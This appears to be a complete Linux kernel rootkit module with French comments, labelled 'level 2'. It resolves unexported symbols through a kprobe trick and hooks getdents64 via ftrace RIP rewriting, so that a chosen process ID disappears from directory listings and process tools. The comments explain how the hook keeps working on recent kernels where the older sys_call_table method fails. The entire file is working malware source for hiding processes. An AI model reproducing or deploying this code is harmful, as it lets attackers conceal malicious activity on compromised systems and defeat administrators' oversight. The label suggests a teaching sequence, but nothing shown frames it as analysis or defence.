#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/dirent.h>
#include <linux/uaccess.h>
#include <linux/kprobes.h>
#include <linux/ftrace.h>
#include <linux/slab.h>
#include <linux/string.h>

/*
 * Niveau 2 : interception de getdents64 par ftrace.
 *
 * Le hook classique de sys_call_table ne fonctionne plus sur les noyaux >= 6.9 :
 * le dispatch des appels systeme x86-64 passe desormais par un switch genere a la
 * compilation (x64_sys_call), plus par l'indexation de sys_call_table. On remplace
 * donc la fonction __x64_sys_getdents64 elle-meme via ftrace (reecriture de RIP),
 * ce qui reste fonctionnel sur les noyaux recents.
 */

static char *hidden_pid = "12345";
module_param(hidden_pid, charp, 0644);
MODULE_PARM_DESC(hidden_pid, "PID (nom d'entree /proc) a masquer des listings de repertoire");

/* Signature des wrappers de syscall modernes : un seul argument pt_regs. */
typedef asmlinkage long (*syscall_wrapper_t)(const struct pt_regs *);

static syscall_wrapper_t real_getdents64;
static unsigned long getdents64_addr;

/* Resout l'adresse d'un symbole non exporte via l'astuce kprobe (kernels >= 5.7). */
static unsigned long lookup_name(const char *name)
{
	struct kprobe kp = { .symbol_name = "kallsyms_lookup_name" };
	unsigned long (*kallsyms_lookup_name_func)(const char *);
	unsigned long addr;

	if (register_kprobe(&kp) < 0)
		return 0;
	kallsyms_lookup_name_func = (void *)kp.addr;
	unregister_kprobe(&kp);

	addr = kallsyms_lookup_name_func(name);
	return addr;
}

/*
 * Notre remplacement de getdents64. On appelle le vrai syscall, puis on retire du
 * buffer renvoye en espace utilisateur l'entree dont le nom vaut hidden_pid.
 */
static asmlinkage long fh_getdents64(const struct pt_regs *regs)
{
	/* ABI x86-64 : rdi=fd, rsi=dirent (buffer user), rdx=count. */
	struct linux_dirent64 __user *dirent =
		(struct linux_dirent64 __user *)regs->si;

	long ret = real_getdents64(regs);
	char *kbuf;
	unsigned long offset = 0;

	if (ret <= 0 || !hidden_pid)
		return ret;

	kbuf = kmalloc(ret, GFP_KERNEL);
	if (!kbuf)
		return ret;

	if (copy_from_user(kbuf, dirent, ret)) {
		kfree(kbuf);
		return ret;
	}

	while (offset < ret) {
		struct linux_dirent64 *d = (struct linux_dirent64 *)(kbuf + offset);

		if (strcmp(d->d_name, hidden_pid) == 0) {
			unsigned long reclen = d->d_reclen;
			unsigned long bytes_to_move = ret - (offset + reclen);

			memmove(d, (char *)d + reclen, bytes_to_move);
			ret -= reclen;
			continue; /* ne pas avancer : re-examiner a ce meme offset */
		}
		offset += d->d_reclen;
	}

	if (copy_to_user(dirent, kbuf, ret)) {
		kfree(kbuf);
		return ret;
	}

	kfree(kbuf);
	return ret;
}

/*
 * Callback ftrace : a chaque entree dans __x64_sys_getdents64, on detourne RIP vers
 * notre fonction. Le test within_module evite la recursion infinie quand fh_getdents64
 * appelle lui-meme le vrai syscall (l'appelant est alors notre module).
 */
static void notrace fh_thunk(unsigned long ip, unsigned long parent_ip,
			     struct ftrace_ops *ops, struct ftrace_regs *fregs)
{
	struct pt_regs *regs = ftrace_get_regs(fregs);

	if (!within_module(parent_ip, THIS_MODULE))
		regs->ip = (unsigned long)fh_getdents64;
}

static struct ftrace_ops fh_ops = {
	.func = fh_thunk,
	.flags = FTRACE_OPS_FL_SAVE_REGS |
		 FTRACE_OPS_FL_RECURSION |
		 FTRACE_OPS_FL_IPMODIFY,
};

static int __init rootkit_init(void)
{
	int err;

	getdents64_addr = lookup_name("__x64_sys_getdents64");
	if (!getdents64_addr) {
		printk(KERN_ERR "level2: __x64_sys_getdents64 introuvable\n");
		return -ENOENT;
	}
	real_getdents64 = (syscall_wrapper_t)getdents64_addr;

	err = ftrace_set_filter_ip(&fh_ops, getdents64_addr, 0, 0);
	if (err) {
		printk(KERN_ERR "level2: ftrace_set_filter_ip = %d\n", err);
		return err;
	}

	err = register_ftrace_function(&fh_ops);
	if (err) {
		printk(KERN_ERR "level2: register_ftrace_function = %d\n", err);
		ftrace_set_filter_ip(&fh_ops, getdents64_addr, 1, 0);
		return err;
	}

	printk(KERN_INFO "level2: hook getdents64 installe (pid cache='%s')\n", hidden_pid);
	return 0;
}

static void __exit rootkit_exit(void)
{
	unregister_ftrace_function(&fh_ops);
	ftrace_set_filter_ip(&fh_ops, getdents64_addr, 1, 0);
	printk(KERN_INFO "level2: hook getdents64 retire\n");
}

module_init(rootkit_init);
module_exit(rootkit_exit);
MODULE_LICENSE("GPL");
